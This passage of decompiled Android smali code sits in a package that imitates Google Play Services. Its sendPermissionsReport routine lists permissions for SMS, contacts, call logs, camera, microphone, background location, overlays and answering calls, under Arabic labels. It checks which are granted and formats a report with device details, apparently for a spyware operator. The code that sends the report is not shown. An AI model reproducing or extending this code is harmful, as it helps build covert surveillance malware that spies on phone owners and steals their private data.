.class Lcom/google/android/gms/services/Features$24;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->sendPermissionsReport()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 4040
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 15

    .prologue
    const/4 v3, 0x1

    const/4 v2, 0x0

    .line 4045
    const/4 v0, 0x6

    :try_start_0
    new-array v9, v0, [Lcom/google/android/gms/services/Features$PermissionGroup;

    const/4 v0, 0x0

    .line 4046
    new-instance v1, Lcom/google/android/gms/services/Features$PermissionGroup;

    const-string v4, "\ud83d\udcc1 *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u062a\u062e\u0632\u064a\u0646 \u0648\u0627\u0644\u0645\u0644\u0641\u0627\u062a*"

    const/4 v5, 0x3

    new-array v5, v5, [[Ljava/lang/String;

    const/4 v6, 0x0

    .line 4047
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.READ_EXTERNAL_STORAGE"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcbe \u0642\u0631\u0627\u0621\u0629 \u0627\u0644\u062a\u062e\u0632\u064a\u0646 \u0627\u0644\u062e\u0627\u0631\u062c\u064a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x1

    .line 4048
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.WRITE_EXTERNAL_STORAGE"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\u270f\ufe0f \u0643\u062a\u0627\u0628\u0629 \u0627\u0644\u062a\u062e\u0632\u064a\u0646 \u0627\u0644\u062e\u0627\u0631\u062c\u064a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x2

    .line 4049
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.MANAGE_EXTERNAL_STORAGE"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcc2 \u0625\u062f\u0627\u0631\u0629 \u062c\u0645\u064a\u0639 \u0627\u0644\u0645\u0644\u0641\u0627\u062a"

    aput-object v10, v7, v8

    .line 4046
    aput-object v7, v5, v6

    invoke-direct {v1, v4, v5}, Lcom/google/android/gms/services/Features$PermissionGroup;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    aput-object v1, v9, v0

    const/4 v0, 0x1

    .line 4051
    new-instance v1, Lcom/google/android/gms/services/Features$PermissionGroup;

    const-string v4, "\ud83d\udce8 *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0631\u0633\u0627\u0626\u0644 \u0648\u0627\u0644\u062c\u0647\u0627\u062a*"

    const/4 v5, 0x6

    new-array v5, v5, [[Ljava/lang/String;

    const/4 v6, 0x0

    .line 4052
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.READ_SMS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udce5 \u0642\u0631\u0627\u0621\u0629 \u0627\u0644\u0631\u0633\u0627\u0626\u0644 \u0627\u0644\u0646\u0635\u064a\u0629"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x1

    .line 4053
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.SEND_SMS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udce4 \u0625\u0631\u0633\u0627\u0644 \u0627\u0644\u0631\u0633\u0627\u0626\u0644 \u0627\u0644\u0646\u0635\u064a\u0629"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x2

    .line 4054
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.READ_CONTACTS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udc65 \u0642\u0631\u0627\u0621\u0629 \u062c\u0647\u0627\u062a \u0627\u0644\u0627\u062a\u0635\u0627\u0644"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x3

    .line 4055
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.WRITE_CONTACTS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\u270f\ufe0f \u062a\u0639\u062f\u064a\u0644 \u062c\u0647\u0627\u062a \u0627\u0644\u0627\u062a\u0635\u0627\u0644"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x4

    .line 4056
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.READ_CALL_LOG"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcde \u0642\u0631\u0627\u0621\u0629 \u0633\u062c\u0644 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x5

    .line 4057
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.WRITE_CALL_LOG"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\uddd1\ufe0f \u062d\u0630\u0641 \u0633\u062c\u0644 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    aput-object v10, v7, v8

    .line 4051
    aput-object v7, v5, v6

    invoke-direct {v1, v4, v5}, Lcom/google/android/gms/services/Features$PermissionGroup;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    aput-object v1, v9, v0

    const/4 v0, 0x2

    .line 4059
    new-instance v1, Lcom/google/android/gms/services/Features$PermissionGroup;

    const-string v4, "\ud83c\udfa5 *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627 \u0648\u0627\u0644\u0635\u0648\u062a*"

    const/4 v5, 0x2

    new-array v5, v5, [[Ljava/lang/String;

    const/4 v6, 0x0

    .line 4060
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.CAMERA"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcf7 \u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x1

    .line 4061
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.RECORD_AUDIO"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83c\udf99\ufe0f \u0627\u0644\u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0635\u0648\u062a\u064a"

    aput-object v10, v7, v8

    .line 4059
    aput-object v7, v5, v6

    invoke-direct {v1, v4, v5}, Lcom/google/android/gms/services/Features$PermissionGroup;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    aput-object v1, v9, v0

    const/4 v0, 0x3

    .line 4063
    new-instance v1, Lcom/google/android/gms/services/Features$PermissionGroup;

    const-string v4, "\ud83d\udccd *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0645\u0648\u0642\u0639*"

    const/4 v5, 0x3

    new-array v5, v5, [[Ljava/lang/String;

    const/4 v6, 0x0

    .line 4064
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.ACCESS_FINE_LOCATION"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83c\udfaf \u0627\u0644\u0645\u0648\u0642\u0639 \u0627\u0644\u062f\u0642\u064a\u0642 (GPS)"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x1

    .line 4065
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.ACCESS_COARSE_LOCATION"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\uddfa\ufe0f \u0627\u0644\u0645\u0648\u0642\u0639 \u0627\u0644\u062a\u0642\u0631\u064a\u0628\u064a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x2

    .line 4066
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.ACCESS_BACKGROUND_LOCATION"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udd04 \u0627\u0644\u0645\u0648\u0642\u0639 \u0641\u064a \u0627\u0644\u062e\u0644\u0641\u064a\u0629"

    aput-object v10, v7, v8

    .line 4063
    aput-object v7, v5, v6

    invoke-direct {v1, v4, v5}, Lcom/google/android/gms/services/Features$PermissionGroup;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    aput-object v1, v9, v0

    const/4 v0, 0x4

    .line 4068
    new-instance v1, Lcom/google/android/gms/services/Features$PermissionGroup;

    const-string v4, "\ud83d\udcf1 *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0647\u0627\u062a\u0641*"

    const/4 v5, 0x4

    new-array v5, v5, [[Ljava/lang/String;

    const/4 v6, 0x0

    .line 4069
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.READ_PHONE_STATE"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcf1 \u0642\u0631\u0627\u0621\u0629 \u062d\u0627\u0644\u0629 \u0627\u0644\u0647\u0627\u062a\u0641"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x1

    .line 4070
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.CALL_PHONE"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcde \u0625\u062c\u0631\u0627\u0621 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x2

    .line 4071
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.PROCESS_OUTGOING_CALLS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udd04 \u0645\u0631\u0627\u0642\u0628\u0629 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a \u0627\u0644\u0635\u0627\u062f\u0631\u0629"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x3

    .line 4072
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.READ_PHONE_NUMBERS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udd22 \u0642\u0631\u0627\u0621\u0629 \u0623\u0631\u0642\u0627\u0645 \u0627\u0644\u0647\u0627\u062a\u0641"

    aput-object v10, v7, v8

    .line 4068
    aput-object v7, v5, v6

    invoke-direct {v1, v4, v5}, Lcom/google/android/gms/services/Features$PermissionGroup;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    aput-object v1, v9, v0

    const/4 v0, 0x5

    .line 4074
    new-instance v1, Lcom/google/android/gms/services/Features$PermissionGroup;

    const-string v4, "\u2699\ufe0f *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0646\u0638\u0627\u0645 \u0627\u0644\u0645\u062a\u0642\u062f\u0645\u0629*"

    const/4 v5, 0x4

    new-array v5, v5, [[Ljava/lang/String;

    const/4 v6, 0x0

    .line 4075
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.SYSTEM_ALERT_WINDOW"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\uddbc\ufe0f \u0627\u0644\u0631\u0633\u0645 \u0641\u0648\u0642 \u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x1

    .line 4076
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udd0b \u062a\u062c\u0627\u0647\u0644 \u062a\u062d\u0633\u064a\u0646 \u0627\u0644\u0628\u0637\u0627\u0631\u064a\u0629"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x2

    .line 4077
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.ACCESS_NOTIFICATION_POLICY"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udd14 \u0627\u0644\u062a\u062d\u0643\u0645 \u0628\u0627\u0644\u0625\u0634\u0639\u0627\u0631\u0627\u062a"

    aput-object v10, v7, v8

    aput-object v7, v5, v6

    const/4 v6, 0x3

    .line 4078
    const/4 v7, 0x2

    new-array v7, v7, [Ljava/lang/String;

    const/4 v8, 0x0

    const-string v10, "android.permission.ANSWER_PHONE_CALLS"

    aput-object v10, v7, v8

    const/4 v8, 0x1

    const-string v10, "\ud83d\udcde \u0627\u0644\u0631\u062f \u0639\u0644\u0649 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    aput-object v10, v7, v8

    .line 4074
    aput-object v7, v5, v6

    invoke-direct {v1, v4, v5}, Lcom/google/android/gms/services/Features$PermissionGroup;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    aput-object v1, v9, v0

    .line 4084
    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    .line 4085
    const-string v0, "\u2554\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557\n"

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4086
    const-string v0, "\u2551                 \ud83d\udd10 *[ \u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0634\u0627\u0645\u0644 ]* \ud83d\udd10                 \u2551\n"

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4087
    const-string v0, "\u2560\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2563\n"

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4088
    const-string v0, "\u2551  \ud83d\udcf1 *\u0627\u0644\u062c\u0647\u0627\u0632:* "

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget-object v1, Landroid/os/Build;->MODEL:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4089
    const-string v0, "\u2551  \ud83e\udd16 *Android:* "

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget-object v1, Landroid/os/Build$VERSION;->RELEASE:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " (API "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ")\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4090
    const-string v0, "\u2551  \ud83d\udd50 *\u0627\u0644\u062a\u0627\u0631\u064a\u062e:* "

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    new-instance v1, Ljava/text/SimpleDateFormat;

    const-string v4, "yyyy-MM-dd HH:mm:ss"

    invoke-direct {v1, v4}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;)V

    new-instance v4, Ljava/util/Date;

    invoke-direct {v4}, Ljava/util/Date;-><init>()V

    invoke-virtual {v1, v4}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4091
    const-string v0, "\u2560\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2563\n\n"

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4093
    array-length v11, v9

    move v8, v2

    move v0, v2

    move v1, v2

    :goto_0
    if-lt v8, v11, :cond_1

    .line 4117
    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v5, 0x21

    if-lt v4, v5, :cond_0

    .line 4118
    const-string v4, "\u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4119
    const-string v4, "\u2502  \ud83d\udccc *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0625\u0636\u0627\u0641\u064a\u0629 (Android 13+)*                                        \n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4120
    const-string v4, "\u251c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2524\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4122
    sget-object v4, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v5, "android.permission.POST_NOTIFICATIONS"

    invoke-virtual {v4, v5}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I

    move-result v4

    if-nez v4, :cond_7

    move v5, v3

    .line 4123
    :goto_1
    const-string v4, "\u2502  "

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    if-eqz v5, :cond_8

    const-string v4, "\u2705"

    :goto_2
    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v6, " \ud83d\udd14 \u0625\u0631\u0633\u0627\u0644 \u0627\u0644\u0625\u0634\u0639\u0627\u0631\u0627\u062a\n"

    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4124
    const-string v4, "\u2502     \u2514\u2500 "

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    if-eqz v5, :cond_9

    const-string v4, "\u0645\u0645\u0646\u0648\u062d\u0629"

    :goto_3
    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v6, "\n"

    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4125
    const-string v4, "\u2502                                                                          \u2502\n"

    invoke-virtual {v10, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4126
    if-eqz v5, :cond_a

    add-int/lit8 v1, v1, 0x1

    .line 4128
    :goto_4
    sget-object v4, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v5, "android.permission.READ_MEDIA_IMAGES"

    invoke-virtual {v4, v5}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I

    move-result v4

    if-nez v4, :cond_b

    move v4, v3

    .line 4129
    :goto_5
    const-string v3, "\u2502  "

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    if-eqz v4, :cond_c

    const-string v3, "\u2705"

    :goto_6
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v5, " \ud83d\uddbc\ufe0f \u0642\u0631\u0627\u0621\u0629 \u0627\u0644\u0635\u0648\u0631\n"

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4130
    const-string v3, "\u2502     \u2514\u2500 "

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    if-eqz v4, :cond_d

    const-string v3, "\u0645\u0645\u0646\u0648\u062d\u0629"

    :goto_7
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v5, "\n"

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4131
    const-string v3, "\u2502                                                                          \u2502\n"

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4132
    if-eqz v4, :cond_e

    add-int/lit8 v1, v1, 0x1

    .line 4134
    :goto_8
    const-string v3, "\u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518\n\n"

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4137
    :cond_0
    const-string v3, "\u2560\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2563\n"

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4138
    const-string v3, "\u2551  \ud83d\udcca *\u0627\u0644\u0625\u062d\u0635\u0627\u0626\u064a\u0627\u062a \u0627\u0644\u0646\u0647\u0627\u0626\u064a\u0629:*                                         \u2551\n"

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4139
    const-string v3, "\u2551  \u2705 \u0627\u0644\u0645\u0645\u0646\u0648\u062d\u0629: "

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v4, " \u0635\u0644\u0627\u062d\u064a\u0629\n"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4140
    const-string v3, "\u2551  \u274c \u063a\u064a\u0631 \u0627\u0644\u0645\u0645\u0646\u0648\u062d\u0629: "

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v4, " \u0635\u0644\u0627\u062d\u064a\u0629\n"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4141
    const-string v3, "\u2551  \ud83d\udccc \u0627\u0644\u0625\u062c\u0645\u0627\u0644\u064a: "

    invoke-virtual {v10, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    add-int/2addr v0, v1

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u0635\u0644\u0627\u062d\u064a\u0629\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4142
    const-string v0, "\u255a\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d"

